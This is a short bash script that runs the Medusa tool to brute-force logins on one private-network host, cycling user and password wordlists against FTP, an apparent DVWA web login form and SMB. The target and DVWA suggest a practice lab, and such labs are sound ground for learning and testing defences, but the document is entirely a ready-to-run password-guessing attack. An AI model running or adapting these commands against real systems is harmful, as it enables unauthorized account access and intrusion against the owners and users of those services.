#!/usr/bin/env bash
TARGET="192.168.56.102"
U="wordlists/users.txt"
P="wordlists/passes.txt"

echo "[+] FTP"
medusa -h $TARGET -U $U -P $P -M ftp

echo "[+] DVWA HTTP-form"
medusa -h $TARGET -U $U -P $P -M http-form-post \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:S=Welcome"

echo "[+] SMB"
medusa -h $TARGET -U $U -P $P -M smbnt